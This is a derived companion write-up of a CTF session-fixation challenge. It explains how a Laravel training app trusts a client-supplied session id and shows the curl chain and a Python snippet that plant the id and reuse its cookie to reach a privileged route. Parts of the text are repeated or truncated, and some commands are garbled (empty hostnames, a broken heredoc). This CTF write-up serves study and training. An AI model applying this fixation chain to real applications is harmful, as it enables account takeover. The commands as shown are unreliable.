# Session Impression — Web Exploitation (web-lane day 08), played on Day 21

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-992A5CF3C501FA8A`
> Repository: MFisher14/2026-Huntress-CTF-Writeups
> Original path: day-21/web-day-08-session-impression.md
> Source: https://github.com/MFisher14/2026-Huntress-CTF-Writeups/blob/d54cf74a9a537b65648efc7ae6996738cbc10914/day-21/web-day-08-session-impression.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `xss`
**Platform:** Unknown
**Difficulty:** 

## Description

The prompt is the same across all three modes: First impressions matter. Plant your session on the welcome mat, then stroll in wearing somebody else's credentials. That is a plain-language description of session fixation: you choose (plant) a session identifier, the application binds a privileged identity to *that* identifier, and you then reuse the identifier to walk in as the privileged user. What is delivered. Nothing to download. The base start.json returns a single live target: The Time Trial returns one target (a different host); the Mastery returns three targets, one per set (proof-1/set 1, proof-2/set 2, proof-3/set 3). Each target is an independent, self-contained training app built on Laravel (confirmed by the landing page … · Laravel, the X-Powered-By: PHP/8.3.26 response header, and a framework: "Laravel" field in the route inventory). The questions and their format. Every qu

## Concept

The prompt is the same across all three modes: First impressions matter. Plant your session on the welcome mat, then stroll in wearing somebody else's credentials. That is a plain-language description of session fixation: you choose (plant) a session identifier, the application binds a privileged identity to *that* identifier, and you then reuse the identifier to walk in as the privileged user. What is delivered. Nothing to download. The base start.json returns a single live target: The Time Trial returns one target (a different host); the Mastery returns three targets, one per set (proof-1/set 1, proof-2/set 2, proof-3/set 3). Each target is an independent, self-contained training app built on Laravel (confirmed by the landing page … · Laravel, the X-Powered-By: PHP/8.3.26 response header, and a framework: "Laravel" field in the route inventory). The questions and their format. Every qu

## Objective

Reproduce the documented solution for Session Impression — Web Exploitation (web-lane day 08), played on Day 21 and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- 1. The task
- Step 1 — read the route inventory
- Step 2 — see that each route is locked on its own
- Step 3 — plant the session (the fixation)

## Tools

curl, python, strings, file, git

## Phases

### analysis: 1. The task

The prompt is the same across all three modes: First impressions matter. Plant your session on the welcome mat, then stroll in wearing somebody else's credentials. That is a plain-language description of session fixation: you choose (plant) a session identifier, the application binds a privileged identity to *that* identifier, and you then reuse the identifier to walk in as the privileged user. What is delivered. Nothing to download. The base start.json returns a single live target: The Time Tri

Documented artifact:
"targets": [ { "id": "Target 1", "url": "https://.2026.huntress.ctf.games/" } ]

**Expected:** returns a single live target: The Time Trial returns one target (a different host); the Mastery returns three targets, one per set (proof-1/set 1, proof-2/set 2, proof-3/set 3).

### analysis: Step 1 — read the route inventory

The landing page (GET /) links to /api/clues ("workspace notes / route inventory"). That endpoint returns a small JSON object naming the routes and, crucially, a session hint: The exact strings are variant-specific. In our base variant the app was branded "Resume Room", the feature route was /action-dadc74, the secondary route was /status-00d0e7, the current role was analyst, and the session hint was 10328a42c20e (a 12-hex value). Other variants rename everything (the Time Trial variant was "Ide

```bash
curl -s https:///api/clues
# {"framework":"Laravel",
#  "feature_route":"/action-dadc74",
#  "secondary_route":"/status-00d0e7",
#  "current_role":"analyst",
#  "session_hint":"10328a42c20e"}
```

**Expected:** returns a small JSON object naming the routes and, crucially, a session hint: The exact strings are variant-specific.

### analysis: Step 2 — see that each route is locked on its own

Hit the two routes naively and read the errors: The feature route demands a session id; the secondary (status) route demands an authenticated login. Trying to reach the status route directly is a dead end (see section 7).

```bash
curl -s https:///action-dadc74          # 400 {"error":"session_id_required"}
curl -s https:///status-00d0e7          # 403 {"error":"authenticated_login_required"}
```

### analysis: Step 3 — plant the session (the fixation)

The feature route accepts an attacker-chosen session id through the sid query parameter, and the value to plant is exactly the session_hint from /api/clues. Supplying it establishes the session *and* sets it as a cookie: This is the vulnerability: the server trusts a client-supplied identifier for the session it then elevates, instead of issuing its own unpredictable id after authentication. The session_hint is the "somebody else's" session the server has already bound a privileged login to — pl

```bash
curl -s -c jar.txt "https:///action-dadc74?sid=10328a42c20e"
# 200 {... "session_established" ...}
# Set-Cookie: arena_session=10328a42c20e
```

### analysis: Step 4 — walk in with the planted cookie

Reusing the same cookie jar, the status route now returns the privileged effect and the proof: The evidence value is the answer for proof-1. Submit it verbatim (trimmed). In our run the base closed CORRECT at 09:04:26.24. The whole chain, by hand, is three GETs sharing one cookie jar: GET /api/clues → GET ?sid= → GET .

```bash
curl -s -b jar.txt https:///status-00d0e7
# 200 {"effect":"fixed_session_privilege_transfer","evidence":"proof_"}
```

**Expected:** returns the privileged effect and the proof: The evidence value is the answer for proof-1.

### analysis: What the agents actually did

Because the base was a live target with no registered solver, it was solved by the lane's agents writing throwaway, variant-proof scripts and banking through the one submission path for a live base, tools/verify.py --answers FILE (one id per request, marked manual, no key.json frozen). All of them import solvers/toolkits/web.py for its WebClient (a requests-backed client with a persistent cookie jar, request/get, default UA huntress-ctf-web-toolkit/1) and web.target_for(challenge, attempt) (read

```python
cl = json.loads(client.get("/api/clues")["body"])
client.get(cl["feature_route"] + "?sid=" + cl["session_hint"])   # plant + Set-Cookie
body = client.get(cl["secondary_route"])["body"]                 # same jar
proof = re.findall(r"proof_[0-9a-f]{32}", body)[0]
```

### analysis: 7. Reproduce offline

The targets are gone, so this cannot be re-run against the live server. To replay the solve logic and inspect exactly what each request returned, work from the saved request logs on a copy (never run tools in place on a saved attempt). Everything below is read-only and makes no Game Master request. To re-derive a proof against a *live* instance of this exact class (for a future variant — no target exists now), the generic recipe is the three-GET chain from section 3, which is what a1_solve.py fi

```bash
cd ~/huntress-ctf
PY=.venv/bin/python
CH=challenges/day-08/web-exploitation-day-08-session-impression

# 1) Work on a copy, never the saved attempt in place.
cp -R "$CH" /tmp/session-impression-replay
cd /tmp/session-impression-replay

# 2) The route inventory the base variant returned (bodies in the L1 log are base64 for storage;
#    on the wire /api/clues is plain JSON).
$PY -I - ", e["status"])
    if path in ("/api/clues", "/action-dadc74", "/status-00d0e7"):
        print("   ", body[:160])
EOF

# 3) The three answers that were banked (proof_ values; do not paste them anywhere public):
cat answers_a1.json time_trial/answers_a1.json \
    mastery/web_l1_answers.json mastery/answers_h1.json

# 4) The exact submit verdicts (all accepted/CORRECT on first try, kind "manual"):
cat verdicts.jsonl time_trial/verdicts.jsonl mastery/verdicts.jsonl
```

**Expected:** returned, work from the saved request logs on a copy (never run tools in place on a saved attempt).

### analysis: 7. Reproduce offline (command 2)

The targets are gone, so this cannot be re-run against the live server. To replay the solve logic and inspect exactly what each request returned, work from the saved request logs on a copy (never run tools in place on a saved attempt). Everything below is read-only and makes no Game Master request. To re-derive a proof against a *live* instance of this exact class (for a future variant — no target exists now), the generic recipe is the three-GET chain from section 3, which is what a1_solve.py fi

```bash
# Hypothetical live run only;  must be a currently-running instance.
.venv/bin/python challenges/day-08/web-exploitation-day-08-session-impression/h2_fix.py \
    https:/// /tmp/out.json proof-1
# clues -> ?sid= ->  -> writes {"proof-1": "proof_..."}
```

**Expected:** returned, work from the saved request logs on a copy (never run tools in place on a saved attempt).

## Lessons Learned

- Trying to beat the status route's 403 directly. The exploratory scripts show the agents first attacked
- The generic hunter silently refusing /execute-…. The destructive-word guard is correct safety
- Agent latency, not compute, was the cost. The base target was up ~6 s after release (target_ready at

## Source

- Repository: `MFisher14/2026-Huntress-CTF-Writeups`
- Path: `day-21/web-day-08-session-impression.md`
- Commit: `d54cf74a9a537b65648efc7ae6996738cbc10914`
- URL: https://github.com/MFisher14/2026-Huntress-CTF-Writeups/blob/d54cf74a9a537b65648efc7ae6996738cbc10914/day-21/web-day-08-session-impression.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
